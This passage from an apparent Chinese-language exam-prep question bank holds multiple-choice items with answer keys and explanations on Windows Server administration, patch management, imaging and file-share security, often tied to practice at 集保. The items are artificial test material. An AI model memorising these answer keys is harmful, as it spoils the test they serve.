          "text": "自動將讀寫頻繁的熱門資料（Hot Data）動態存放於高速 SSD 固態硬碟階層，而將極少存取的冷門歷史資料（Cold Data）遷移至大容量低成本的傳統 HDD 機械硬碟階層"
        },
        {
          "label": "B",
          "text": "將所有資料全部儲存於快取記憶體中，關機自動遺失"
        },
        {
          "label": "C",
          "text": "強制將新硬碟全部退回原廠"
        },
        {
          "label": "D",
          "text": "限制使用者每天只能讀取一個檔案"
        }
      ],
      "answer": "A",
      "analysis": "Storage Tiering 兼顧了 SSD 的極致 I/O 吞吐效能與 HDD 的低廉儲存容量成本，由排程工作在背景自動根據資料命中熱度搬遷區塊。",
      "detailedExplanation": {
        "keyConcept": "Windows Server 階層式儲存 (Tiering) 最佳化",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "此技術更可結合寫入快取 (Write-Back Cache)，吸收瞬間爆發性的 I/O 寫入尖峰，提升系統整體反應速度。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，熱資料放 SSD，冷資料放 HDD。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在建置海量非結構化法規歸檔檔案庫時，利用儲存階層技術大幅優化硬體採購成本。"
          }
        ]
      }
    },
    {
      "id": 179,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "核心註冊表修復",
      "stem": "當 Windows 伺服器因為非預期斷電導致系統登錄檔區段（Registry Hives，如 SYSTEM 或 SOFTWARE）損毀而無法正常開機時，管理員在修復環境中最常從哪一個歷史影子複本或備份目錄提取未損壞的登錄檔進行搶救？",
      "options": [
        {
          "label": "A",
          "text": "Windows\\System32\\config\\RegBack (或自 VSS 磁碟陰影複製中提取備份 Hives)"
        },
        {
          "label": "B",
          "text": "資源回收筒"
        },
        {
          "label": "C",
          "text": "Google 搜尋引擎首頁"
        },
        {
          "label": "D",
          "text": "C:\\Windows\\Temp"
        }
      ],
      "answer": "A",
      "analysis": "Windows 在 config 目錄下存放 SAM, SECURITY, SOFTWARE, SYSTEM, DEFAULT 等核心註冊表檔案。當其損毀時，自 VSS 快照中提取未損毀的 Registry 複本覆蓋是救援系統開機的重要技巧。",
      "detailedExplanation": {
        "keyConcept": "Windows Registry 核心機碼修復與結構",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "注意：Windows 10 1803 之後微軟預設停用 RegBack 自動備份以節省磁碟空間，但可透過 GPO 或排程重新啟用。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，RegBack 與 VSS 是登錄檔備份庫。(B)(C)(D) 無法修復系統核心。"
          },
          {
            "title": "集保實務連結",
            "content": "集保維運工程師具備 Windows PE 救援與離線註冊表修復技能，確保關鍵伺服器突發故障能現場快速起死回生。"
          }
        ]
      }
    },
    {
      "id": 180,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "系統效能監控 (ResMon)",
      "stem": "當 OA 使用者回報電腦磁碟使用率持續 100% 導致系統嚴重卡頓，但傳統工作管理員無法看清究竟是哪一個檔案正在被大量讀寫時，維運人員最常開啟微軟哪一個內建視覺化進階工具進行深層檔案 I/O 排查？",
      "options": [
        {
          "label": "A",
          "text": "資源監視器 (Resource Monitor, resmon.exe)"
        },
        {
          "label": "B",
          "text": "小畫家"
        },
        {
          "label": "C",
          "text": "計算機"
        },
        {
          "label": "D",
          "text": "字元對應表"
        }
      ],
      "answer": "A",
      "analysis": "`resmon.exe` 的「磁碟」索引標籤能即時列出：哪一個行程、正在讀寫哪一個具體檔案路徑（精確到檔名）、其每秒讀取/寫入位元組數與回應時間 (Response Time)，是抓出隱蔽背景程式元兇的照妖鏡。",
      "detailedExplanation": {
        "keyConcept": "資源監視器 (Resource Monitor) 端點疑難排解",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "相較於工作管理員的概括百分比，資源監視器提供具體實體路徑與佇列細節，資安人員亦可藉此觀察是否有可疑程式在背景大量遍歷檔案。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，resmon 提供深層行程與檔案 I/O 關聯。(B)(C)(D) 文書小工具。"
          },
          {
            "title": "集保實務連結",
            "content": "集保一線桌面技術人員將 Resource Monitor 作為端點電腦性能異常排查的標準必用工具。"
          }
        ]
      }
    },
    {
      "id": 181,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "補丁管理 (WSUS 架構)",
      "stem": "在大型企業 Windows 網域環境中，部署「Windows Server Update Services (WSUS)」伺服器的最主要效益為何？",
      "options": [
        {
          "label": "A",
          "text": "集中從微軟官方下載更新，並在內部區域網路由管理員統一審批測試後再分批派送至內部數千台電腦，節省對外網際網路頻寬並控制補丁穩定度"
        },
        {
          "label": "B",
          "text": "全面阻擋微軟發布的所有更新，讓所有電腦維持在最初版本"
        },
        {
          "label": "C",
          "text": "將所有員工電腦自動降級至 Windows 95"
        },
        {
          "label": "D",
          "text": "自動替所有員工填寫請假單"
        }
      ],
      "answer": "A",
      "analysis": "若無 WSUS，數千台 OA 電腦同時上網下載數 GB 的補丁會瞬間癱瘓企業對外專線頻寬；WSUS 僅下載一次，內部區網高速分發，且管理者可依測試群組逐步核准派發。",
      "detailedExplanation": {
        "keyConcept": "WSUS 企業更新集中治理架構",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "WSUS 配合 GPO 指定內部更新伺服器位址（`WUServer` 與 `WUStatusServer`），並產出全網補丁合規率報表。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，頻寬節流、集中審批與合規監控。(B)(C)(D) 與補丁管理目標相反。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所之 OA 與內部伺服器統一由內部專屬 WSUS 伺服器集中受控派送更新。"
          }
        ]
      }
    },
    {
      "id": 182,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "補丁管理策略 (測試環 Deployment Rings)",
      "stem": "金融機構在派送每月份微軟安全更新時，為防止特定更新修補與內部自行開發之關鍵金融業務軟體產生相容性衝突，業界標準的最佳派送策略為？",
      "options": [
        {
          "label": "A",
          "text": "建立分階段部署環 (Deployment Rings，例如：Ring 0 IT資安測試組 -> Ring 1 各單位種子用戶 -> Ring 2 全公司廣泛部署)"
        },
        {
          "label": "B",
          "text": "在第一時間未經任何測試便直接向全體同仁與生產核心伺服器一次性全數強制派發"
        },
        {
          "label": "C",
          "text": "永久拒絕安裝任何安全性更新以確保穩定"
        },
        {
          "label": "D",
          "text": "只在已經遭到駭客入侵後的電腦上安裝更新"
        }
      ],
      "answer": "A",
      "analysis": "Deployment Rings 是微軟與 CIS 強烈推薦的部署模型。前導環（Pilot Ring）先行驗證內部專屬軟體相容性，觀察 3-7 天無異常後，再推進至下一個環，兼顧安全修補與業務穩定。",
      "detailedExplanation": {
        "keyConcept": "補丁部署環 (Deployment Rings) 風險控制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "一旦前導環發現藍屏或業務當機，管理員可立即暫停後續環節的更新核准，將營運衝擊降至最低。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，分階段測試環是金融標準維運實踐。(B) 風險極高。(C) 違反法規。(D) 亡羊補牢已晚。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資訊處對所有安全性更新嚴格落實三階段環狀派送流程，確保結算業務零干擾。"
          }
        ]
      }
    },
    {
      "id": 183,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "端點管理 (Intune 更新類型)",
      "stem": "在 Microsoft Intune 端點更新管理中，「品質更新 (Quality Updates)」與「功能更新 (Feature Updates)」的核心差別為何？",
      "options": [
        {
          "label": "A",
          "text": "品質更新主要包含安全性修補、漏洞修復與錯誤修正（通常每月發布，體積較小）；功能更新則包含全新作業系統功能、新版架構與核心升級（通常每年一次，類似跨版本大改版）"
        },
        {
          "label": "B",
          "text": "品質更新只會在每週五晚上發布，功能更新只在週末發布"
        },
        {
          "label": "C",
          "text": "品質更新會刪除硬碟所有資料，功能更新不會"
        },
        {
          "label": "D",
          "text": "兩者完全沒有任何差別"
        }
      ],
      "answer": "A",
      "analysis": "品質更新 (B Release/Cumulative Updates) 聚焦於安全性與穩定性；功能更新 (Feature Updates, 如 22H2 升級至 23H2/24H2) 則是整體 OS 的換代升級，體積達數 GB 且耗時較長。",
      "detailedExplanation": {
        "keyConcept": "微軟品質更新 vs 功能更新分類剖析",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "Intune 允許管理者分別設定兩者的延遲天數（Deferral Days），例如品質更新延遲 3 天，功能更新延遲 180 天以確保充分測試。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，安全漏洞修正 vs 年度功能換代升級。(B)(C)(D) 錯誤。"
          },
          {
            "title": "集保實務連結",
            "content": "集保對於行動筆電之 Intune 策略，將品質更新設為高優先級強制安裝，功能更新則由專案統籌驗證後批次升級。"
          }
        ]
      }
    },
    {
      "id": 184,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "網路頻寬優化 (Delivery Optimization)",
      "stem": "在現代 Windows 10/11 與 Intune/WSUS 架構中，微軟利用哪一項雲端結合區域網路對等分享（Peer-to-Peer, P2P）的快取技術，大幅減少同辦公室多台電腦重複自外部下載更新的網路頻寬消耗？",
      "options": [
        {
          "label": "A",
          "text": "傳遞最佳化 (Delivery Optimization, DO)"
        },
        {
          "label": "B",
          "text": "BitTorrent"
        },
        {
          "label": "C",
          "text": "藍牙廣播"
        },
        {
          "label": "D",
          "text": "撥接網路"
        }
      ],
      "answer": "A",
      "analysis": "Delivery Optimization (DO) 讓同一辦公室區域網路內的電腦彼此分享已下載好的 Windows 更新套件與 Intune 應用程式，通常可為企業節省 70% 以上的對外網路流量。",
      "detailedExplanation": {
        "keyConcept": "傳遞最佳化 (Delivery Optimization, DO) 技術",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "管理員可透過 GPO/Intune 設定群組模式（Group Mode），限制僅能在同一個 Active Directory 站台或特定網段內相互對等傳輸，符合企業資安邊界。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，微軟官方企業級 P2P 頻寬節流技術。(B) 個人開源軟體。(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保各分部大樓之 OA 終端全面配置 Delivery Optimization，解決數百台電腦同步更新時的頻寬堵塞難題。"
          }
        ]
      }
    },
    {
      "id": 185,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 映像封裝 (Sysprep)",
      "stem": "在製作企業 Windows 標準作業系統金級映像檔（Golden Image）並進行大量派送前，管理員必須在封裝母機上執行 `sysprep.exe /generalize` 命令，其最核心且不可或缺的作用為何？",
      "options": [
        {
          "label": "A",
          "text": "清除該作業系統本機特定的唯一識別碼（如電腦安全識別碼 SID、硬體 GUID 與驅動設定），確保派發複製出的每一台電腦在加入網域時擁有全新的唯一 SID，防止 SID 衝突引發網域信任崩潰"
        },
        {
          "label": "B",
          "text": "自動在硬碟中安裝最新款遊戲"
        },
        {
          "label": "C",
          "text": "銷毀電腦的主機板零件"
        },
        {
          "label": "D",
          "text": "將硬碟檔案全部轉換為 PDF"
        }
      ],
      "answer": "A",
      "analysis": "若直接以 Ghost/Clone 複製未執行 Sysprep Generalize 的電腦，所有複製機將擁有完全相同的本機 Machine SID，導致 WSUS 統計覆蓋、SCCM 註冊錯亂與網域 Kerberos 憑證碰撞。",
      "detailedExplanation": {
        "keyConcept": "Sysprep 一般化 (Generalize) 與 SID 唯一性原則",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "Sysprep 執行時搭配 `/oobe /shutdown`，關機後方可捕捉映像檔（.wim），是企業桌面標準化部署的必備金律。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，剝除專屬 SID 與硬體識別碼達成一般化。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保新進同仁電腦之標準 SOE 映像檔均嚴格遵從 Sysprep 流程產製，杜絕網域身分衝突。"
          }
        ]
      }
    },
    {
      "id": 186,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 映像維護 (DISM)",
      "stem": "在 Windows 系統管理中，微軟官方提供用於離線或線上掛載 Windows 映像檔（.wim / .esd）、新增整合安全補丁、注入驅動程式或修復損毀系統元件的強大命令列工具為？",
      "options": [
        {
          "label": "A",
          "text": "部署映像服務與管理 (Deployment Image Servicing and Management, DISM.exe)"
        },
        {
          "label": "B",
          "text": "剪取工具 (SnippingTool.exe)"
        },
        {
          "label": "C",
          "text": "錄音機"
        },
        {
          "label": "D",
          "text": "小畫家 3D"
        }
      ],
      "answer": "A",
      "analysis": "`DISM.exe` 是 Windows 系統部署與修復的核心瑞士刀。例如修復系統元件損毀常用的經典指令：`DISM.exe /Online /Cleanup-Image /RestoreHealth` 搭配 `sfc /scannow`。",
      "detailedExplanation": {
        "keyConcept": "DISM.exe 映像維護與修復實戰",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "維運工程師可直接在離線的 install.wim 中以 DISM 滑入最新微軟累積更新修補檔，無需開機重灌，大幅提升母碟維護效率。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，DISM 映像服務管理工具。(B) 截圖。(C) 音訊。(D) 繪圖。"
          },
          {
            "title": "集保實務連結",
            "content": "集保 OA 映像檔維護專案定期以 DISM 注入最新資安補丁與驅動程式，維持母碟常新。"
          }
        ]
      }
    },
    {
      "id": 187,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "驅動程式簽章 (WHQL)",
      "stem": "在 64 位元 (x64) 的現代 Windows 系統核心中，強制要求所有載入核心模式（Kernel-mode）的硬體驅動程式必須具備何種安全屬性，否則系統拒絕載入以防止核心崩潰或 Rootkit 寄生？",
      "options": [
        {
          "label": "A",
          "text": "必須具備經過微軟官方認證與有效數位簽章的「驅動程式簽署（Driver Signature Enforcement, 如 WHQL 認證）」"
        },
        {
          "label": "B",
          "text": "驅動程式檔案大小必須大於 100GB"
        },
        {
          "label": "C",
          "text": "驅動程式檔案必須手動列印成紙本"
        },
        {
          "label": "D",
          "text": "驅動程式必須由電腦機殼製造商手寫保證書"
        }
      ],
      "answer": "A",
      "analysis": "微軟在 64 位元作業系統強制執行「核心模式程式碼簽署 (KMCS)」。任何未簽署或被竄改的 .sys 驅動在開機時會被 Windows 核心直接擋下，徹底封殺了傳統核心層 Rootkit 的滋生土壤。",
      "detailedExplanation": {
        "keyConcept": "Windows 驅動程式簽署強制性 (KMCS / WHQL)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "若攻擊者試圖載入未簽章驅動，必須利用脆弱性驅動攻擊 (BYOVD - Bring Your Own Vulnerable Driver)；微軟現已推出微軟脆弱驅動程式封鎖清單 (Driver Blocklist) 加以防禦。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，微軟官方授權數位簽署驗證。(B)(C)(D) 與系統安全核心機制不符。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所的 OA 端點全面開啟驅動程式封鎖清單與嚴格簽章驗證，防杜惡意驅動入侵底層。"
          }
        ]
      }
    },
    {
      "id": 188,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 更新疑難排解",
      "stem": "當 Windows Update 遭遇嚴重故障（如重複出現下載卡住、更新錯誤碼 0x80070002 等且無法透過正常重試修復）時，維運專員手動清除快取的最標準 SOP 為？",
      "options": [
        {
          "label": "A",
          "text": "暫時停止 Windows Update 與 BITS 服務，將 `C:\\Windows\\SoftwareDistribution` 資料夾重新命名或清空其內部內容，再重新啟動服務並重試更新"
        },
        {
          "label": "B",
          "text": "直接格式化全機硬碟"
        },
        {
          "label": "C",
          "text": "用剪刀剪斷主機板電路"
        },
        {
          "label": "D",
          "text": "將螢幕倒過來擺放"
        }
      ],
      "answer": "A",
      "analysis": "`SoftwareDistribution` 是 Windows Update 存放下載暫存檔與資料庫的核心資料夾。當其內部檔案索引損毀時，停用服務後清空此資料夾能強制系統重建乾淨的更新快取庫，修復絕大部分更新卡頓問題。",
      "detailedExplanation": {
        "keyConcept": "Windows Update 快取清理與修復 SOP",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "完整指令：`net stop wuauserv` -> `net stop bits` -> 刪除 `SoftwareDistribution\\DataStore` 與 `Download` -> `net start wuauserv` -> `usoclient startscan`。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準 SoftwareDistribution 快取清除 SOP。(B)(C)(D) 毀損破壞行為。"
          },
          {
            "title": "集保實務連結",
            "content": "集保桌邊支援工程師將此清除腳本封裝為標準一鍵排障小工具，快速化解同仁端點更新失敗問題。"
          }
        ]
      }
    },
    {
      "id": 189,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 預先安裝環境 (WinPE)",
      "stem": "在大量部署作業系統、裸機復原或離線資安取證時，微軟官方提供的極簡版、直接由記憶體 (RAM-Disk) 載入開機的小型 Windows 作業環境稱為？",
      "options": [
        {
          "label": "A",
          "text": "Windows 預先安裝環境 (Windows Preinstallation Environment, Windows PE / WinPE)"
        },
        {
          "label": "B",
          "text": "Windows 98 第二版"
        },
        {
          "label": "C",
          "text": "MS-DOS 3.0"
        },
        {
          "label": "D",
          "text": "Windows 遊戲專用模式"
        }
      ],
      "answer": "A",
      "analysis": "WinPE 具備 Windows 核心、網路支援與磁碟驅動，能在無作業系統或硬碟故障的機器上開機，由記憶體執行腳本、DISM 映像灌錄或進行離線硬碟取證。",
      "detailedExplanation": {
        "keyConcept": "Windows PE (WinPE) 系統維運職能",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "WinPE 支援透過 USB 隨身碟或 PXE 網路開機 (WDS/SCCM)，是資料中心裸機自動化部署 (Bare-Metal Deployment) 的標準前導環境。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，WinPE 預先安裝環境。(B)(C)(D) 與現代部署架構不符。"
          },
          {
            "title": "集保實務連結",
            "content": "集保維運團隊製作經資安加固之專屬 WinPE 救援隨身碟，支援緊急機房硬碟離線鑑識與快速派盤。"
          }
        ]
      }
    },
    {
      "id": 190,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "端點診斷遙測 (Telemetry)",
      "stem": "針對 Windows 10/11 企業環境的隱私與合規要求，管理員可透過 GPO 或 Intune 將作業系統的「診斷資料（Diagnostic Data / 遙測 Telemetry）」限制在最低等級。在企業版與教育版中，允許設定的最高隱私（資料最少）等級為？",
      "options": [
        {
          "label": "A",
          "text": "診斷資料關閉 / 安全性 (Diagnostic data off / Security - 僅傳送維持 Windows 安全所需的最小遙測)"
        },
        {
          "label": "B",
          "text": "完整 (Full - 將使用者所有鍵盤輸入內容、造訪網址與音訊全數上傳微軟)"
        },
        {
          "label": "C",
          "text": "隨機隨機上傳"
        },
        {
          "label": "D",
          "text": "廣播至全球公眾論壇"
        }
      ],
      "answer": "A",
      "analysis": "Windows 企業版允許將 Telemetry 調降至「Security (0)」或「Diagnostic data off」，僅回傳裝置健全度與防毒安全狀態，完全不回傳使用者個人使用習慣與敏感應用資訊，符合金融嚴格隱私標準。",
      "detailedExplanation": {
        "keyConcept": "Windows 企業遙測 (Telemetry) 等級加固",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在一般家庭版此選項反白受限，僅有 Enterprise 與 Education 版方能享有絕對的商業隱私關閉特權。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Security/Off 最低遙測等級。(B) 為消費級預設之高隱私暴露等級。(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保全體公務電腦強制透過 GPO 鎖定在最低診斷資料等級，確保金融交易環境內部資訊絕不外流。"
          }
        ]
      }
    },
    {
      "id": 191,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows 註冊表架構",
      "stem": "在 Windows 系統註冊表（Registry）的五大預設根機碼中，存放「這台電腦全域所有軟硬體配置、系統驅動程式與全體使用者通用原則」的核心根機碼為？",
      "options": [
        {
          "label": "A",
          "text": "HKEY_LOCAL_MACHINE (HKLM)"
        },
        {
          "label": "B",
          "text": "HKEY_CURRENT_USER (HKCU)"
        },
        {
          "label": "C",
          "text": "HKEY_USERS (HKU)"
        },
        {
          "label": "D",
          "text": "HKEY_CLASSES_ROOT (HKCR)"
        }
      ],
      "answer": "A",
      "analysis": "HKLM 掌管本機所有硬體、驅動程式、系統安全 (SAM/SECURITY) 與全域軟體配置；HKCU 僅掌管當前登入使用者的個性化設定；HKU 存放所有使用者的設定檔；HKCR 掌管副檔名與 COM 元件關聯。",
      "detailedExplanation": {
        "keyConcept": "Windows 註冊表五大根機碼架構解析",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在端點資安加固中，CIS Benchmark 大部分高安全基線設定（如強制安全開機、停用不安全協定、限制外接設備）均寫入在 HKLM 之中。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，HKLM 代表本機全域硬體與系統安全。(B) 僅當前使用者。(C) 全體使用者清單。(D) 檔案關聯。"
          },
          {
            "title": "集保實務連結",
            "content": "集保安全基準腳本統一將關鍵防護參數寫入 HKLM，確保不同同仁輪班登入該電腦時防護一律嚴格生效。"
          }
        ]
      }
    },
    {
      "id": 192,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "服務隔離架構 (svchost)",
      "stem": "在 Windows 工作管理員中，常會看到幾十個「主機處理程序 (svchost.exe)」同時在背景執行。微軟自 Windows 10 1703 (記憶體 > 3.5GB) 開始，將絕大部分系統服務從過去的多服務共用單一進程，拆分改為「個別服務獨立專屬進程」，其背後最關鍵的資安與穩定性優勢為何？",
      "options": [
        {
          "label": "A",
          "text": "當單一服務發生記憶體流失或崩潰時不會牽連其他系統服務，且資安人員與 EDR 能一眼看清究竟是哪一個具體服務消耗 CPU 或對外發起異常網路連線，大幅提升可視性與隔離性"
        },
        {
          "label": "B",
          "text": "純粹為了讓工作管理員視窗變得極其混亂"
        },
        {
          "label": "C",
          "text": "讓電腦開機時間延長至兩小時以防員工偷懶"
        },
        {
          "label": "D",
          "text": "徹底關閉所有 Windows 服務"
        }
      ],
      "answer": "A",
      "analysis": "傳統共用 svchost 導致所有服務混在一起，資安人員難以判斷連線究竟來自 Windows Update 還是被惡意利用的 RPC；獨立進程化大幅增強了可維護性與安全鑑識透明度。",
      "detailedExplanation": {
        "keyConcept": "Windows svchost.exe 服務隔離演進",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "現代 EDR 可直接以 Process ID 鎖定異常行為的特定服務進程進行精準處置，而無須將整個 svchost 殺死導致全機當機藍屏。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，隔離故障、防止連鎖崩潰並強化安全可視性。(B)(C)(D) 與工程設計理念背道而馳。"
          },
          {
            "title": "集保實務連結",
            "content": "集保 SOC 日誌監控利用獨立進程優勢，精確捕捉各系統服務之連線行為，阻斷偽冒服務。"
          }
        ]
      }
    },
    {
      "id": 193,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "檔案系統安全 (NTFS vs Share Permissions)",
      "stem": "同仁在 Windows 檔案伺服器上透過網路芳鄰存取某一共用資料夾時，其「最終有效存取權限（Effective Permissions）」由「共用權限（Share Permissions）」與「NTFS 權限（NTFS Permissions）」共同決定。兩者評估的核心原則為？",
      "options": [
        {
          "label": "A",
          "text": "取兩者之間「最嚴格（Most Restrictive）」的交集權限生效"
        },
        {
          "label": "B",
          "text": "取兩者之間權限最大的一方生效"
        },
        {
          "label": "C",
          "text": "永遠由共用權限決定，完全忽略 NTFS 權限"
        },
        {
          "label": "D",
          "text": "隨機隨機挑選一方生效"
        }
      ],
      "answer": "A",
      "analysis": "網路存取權限評估鐵律：最嚴格原則（Most Restrictive Wins）。例如共用權限設定為「讀取 (Read)」，即使 NTFS 權限設定為「完全控制 (Full Control)」，使用者透過網路存取時最終僅能「讀取」！",
      "detailedExplanation": {
        "keyConcept": "共用權限與 NTFS 權限交互評估原則",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "企業最佳實踐：共用權限設為 `Authenticated Users - Change/Full Control`，而將所有精細的權限控制全部交由底層健全的 NTFS ACLs 來管理。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，最嚴格者勝出。(B) 錯誤，不會取寬鬆聯集。(C)(D) 與 Windows 權限引擎矛盾。"
          },
          {
            "title": "集保實務連結",
            "content": "集保檔案伺服器嚴格依循「共用權限放寬、NTFS 權限精確控管」之業界標準架構進行權限審批管理。"
          }
        ]
      }
    },
    {
      "id": 194,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "檔案目錄保護 (ABE 機制)",
      "stem": "在 Windows 檔案伺服器共用設定中，啟用「存取型列舉 (Access-Based Enumeration, ABE)」功能後，會產生何種顯著的資安保護效果？",
      "options": [
        {
          "label": "A",
          "text": "使用者瀏覽該共用資料夾時，僅能看見「自己具備讀取權限」的子檔案與資料夾；任何使用者未被授權讀取的機密資料夾會直接隱形不可見，防止目錄名稱洩密"
        },
        {
          "label": "B",
          "text": "自動將所有資料夾名稱改為亂碼"
        },
        {
          "label": "C",
          "text": "強制使用者必須手動輸入英文二十六個字母才能打開資料夾"
        },
        {
          "label": "D",
          "text": "將伺服器硬碟格式化"
        }
      ],
      "answer": "A",
      "analysis": "ABE 解決了「即使看得到點不進去，但光看機密資料夾名稱（如『某某公司並購案』）就已外洩重大商業機密」的痛點，實現「無權者見所未見」。",
      "detailedExplanation": {
        "keyConcept": "存取型列舉 (Access-Based Enumeration, ABE) 機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "ABE 由檔案伺服器 CPU 在使用者發起目錄枚舉時動態比對 ACL 遮蔽無權項，大幅提升企業檔案儲存的私密性與外觀整潔度。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，未授權項目動態隱形。(B)(C)(D) 與 ABE 功能完全無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保所有內部共用磁碟全面開啟 ABE，防止跨部門機敏業務檔案清單遭非相關人員窺視。"
          }
        ]
      }
    },
    {
      "id": 195,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "帳號安全 (鎖定與觀察視窗)",
      "stem": "在 Active Directory 帳號鎖定原則中，包含三個核心參數：(1) 帳號鎖定臨界值 (Account Lockout Threshold)、(2) 帳號鎖定期間 (Account Lockout Duration)、(3) 重設帳號鎖定計數器於之後 (Reset Account Lockout Counter After)。關於第 (3) 項參數的正確資安意義為？",
      "options": [
        {
          "label": "A",
          "text": "當使用者連續輸入錯誤密碼時，若在該時間視窗（如 15 分鐘）內沒有再次輸錯，則之前的失敗次數計數器歸零重新計算，防止正常同仁因數天偶發性打錯密碼而無端遭鎖定"
        },
        {
          "label": "B",
          "text": "該參數代表員工的上班工作時間"
        },
        {
          "label": "C",
          "text": "該參數代表電腦螢幕更新率"
        },
        {
          "label": "D",
          "text": "代表重開機花費的秒數"
        }
      ],
      "answer": "A",
      "analysis": "觀察時間視窗（Reset counter after）必須小於或等於鎖定持續時間（Duration）。它定義了判定「連續暴力破解行為」的滑動時間區間，兼顧防爆破與正常人性的容錯。",
      "detailedExplanation": {
        "keyConcept": "Active Directory 帳號鎖定三要素參數聯防",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "金融合規基準通常設定：輸錯 5 次鎖定，鎖定 15 或 30 分鐘（或由管理員解鎖），觀察時間視窗 15 分鐘。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，失敗次數滑動歸零時間視窗。(B)(C)(D) 荒謬干擾項。"
          },
          {
            "title": "集保實務連結",
            "content": "集保網域嚴格配置三合一帳號鎖定原則，並聯動 SIEM 偵測異常短時間連續密碼嘗試事件。"
          }
        ]
      }
    },
    {
      "id": 196,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "預設共享安全 (C$ / ADMIN$)",
      "stem": "Windows 系統預設開啟的隱藏管理共用（Administrative Shares，如 `C$`, `D$`, `ADMIN$`，在網路名稱末尾帶有 `$` 符號），在內網管理中應如何進行資安評估？",
      "options": [
        {
          "label": "A",
          "text": "這些隱藏共用僅允許本機管理員或網域特權管理員存取；但在端點加固最佳實踐中，一般 OA 端點若無遠端維運需要，建議透過註冊表 (AutoShareWks=0) 停用以收斂橫向移動路徑"
        },
        {
          "label": "B",
          "text": "任何網際網路匿名黑客都不需要帳號密碼就能隨意下載 C$ 的所有檔案"
        },
        {
          "label": "C",
          "text": "這些共享檔案會自動被燒毀"
        },
        {
          "label": "D",
          "text": "完全沒有任何電腦會有預設共用"
        }
      ],
      "answer": "A",
      "analysis": "管理共用預設僅限管理員權限存取。但攻擊者在取得本地管理員權限後，常透過 `\\\\Target\\C$` 拷貝後門工具。金融加固指引通常建議停用工作站的 AutoShare，或透過主機防火牆嚴格封鎖外部連入。",
      "detailedExplanation": {
        "keyConcept": "Windows 隱藏管理共用 (Admin Shares) 安全評估",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "伺服器（AutoShareServer）與叢集需保留特定共用，但一般員工個人工作站應進行收斂封鎖。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，預設限管理員，OA 端點建議收斂以縮小攻擊面。(B) 錯誤，需要特權驗證。(C)(D) 與技術實務不符。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在 OA 端點安全基線中限制非管理網段存取 C$ 等隱藏管理通道，防止勒索病毒橫向漫延。"
          }
        ]
      }
    },
    {
      "id": 197,
      "type": "mcq",
